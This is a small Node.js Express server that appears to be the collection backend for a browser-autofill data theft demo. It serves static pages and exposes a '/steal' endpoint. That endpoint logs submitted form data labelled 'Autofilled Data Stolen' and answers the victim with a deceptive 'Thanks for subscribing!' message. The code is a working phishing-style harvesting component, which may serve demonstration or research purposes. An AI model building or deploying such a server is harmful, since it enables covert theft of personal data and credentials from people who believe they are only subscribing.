// Run with: node server.js
const express = require("express");
const path = require("path");
const bodyParser = require("body-parser");

const app = express();
app.use(bodyParser.urlencoded({ extended: true }));

app.use(express.static(path.join(__dirname, 'public')));

app.post("/steal", (req, res) => {
  console.log("💥 Autofilled Data Stolen:", req.body);
  res.send("Thanks for subscribing!");
});

app.listen(9500, () =>
  console.log("🚀 Server running on http://localhost:9500")
);
